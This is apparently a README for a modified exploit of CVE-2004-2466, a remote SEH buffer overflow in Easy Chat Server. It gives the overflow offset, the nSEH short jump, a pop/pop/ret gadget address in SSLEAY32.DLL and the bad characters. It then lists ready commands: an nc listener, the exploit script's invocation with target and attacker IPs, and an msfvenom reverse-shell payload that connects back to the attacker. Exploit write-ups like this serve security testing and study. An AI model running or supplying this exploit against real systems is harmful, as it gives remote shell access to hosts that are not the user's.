# CVE-2004-2466 — Easy Chat Server Remote Stack Buffer Overflow (SEH)

**Application:** EFS Easy Chat Server 1.0 – 3.1
**Type:** Remote Stack Buffer Overflow (SEH overwrite)
**Platform:** Windows
**EDB:** [50999](https://www.exploit-db.com/exploits/50999)
**Tested on:** Windows 10 / Windows 11 Pro x86-64

## Vulnerability

The username field in the HTTP authentication request is passed to `sprintf()` without bounds checking:

```c
sprintf(&FileName, "%susers\\%s", install_path, username);
```

A long username overwrites the SEH chain, allowing arbitrary code execution via a pop/pop/ret gadget in `SSLEAY32.DLL`.

## Modifications from Original

| Field | Original | Fixed |
|-------|----------|-------|
| Target/port | hardcoded `sys.argv` positional | `-t`/`-P` argparse flags |
| Shellcode | Hardcoded meterpreter (192.168.0.162:1990) | msfvenom-generated at runtime |
| Bad chars | `\x00\x20` | `\x00\x0a\x0d\x20` (also excludes CR/LF) |

## SEH Structure

| Component | Value | Notes |
|-----------|-------|-------|
| Junk | `\x41 * 217` | `256 - len(install_path + \users\)` |
| nSEH | `\xeb\x06\x90\x90` | short JMP +6 |
| SEH | `\x86\xae\x01\x10` | pop/pop/ret @ 0x1001AE86 SSLEAY32.DLL |
| NOP sled | `\x90 * 16` | |

> **Note:** Offset (217) assumes install path `C:\EFS Software\Easy Chat Server`.
> Retrieve actual path: `curl http://<target>/unins000.dat | strings | grep -i "easy chat"`
> Then recalculate: `256 - len(path + "\\users\\")`

## Usage

```bash
# Start listener
sudo nc -lvp 4444

# Run exploit
python3 CVE-2004-2466.py -t <target-ip> --lhost <kali-ip>
python3 CVE-2004-2466.py -t <target-ip> --tport 20000 --lhost <kali-ip> --lport 4444
```

## Manual Shellcode Generation

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<ip> LPORT=4444 EXITFUNC=seh -f python -b "\x00\x0a\x0d\x20"
```
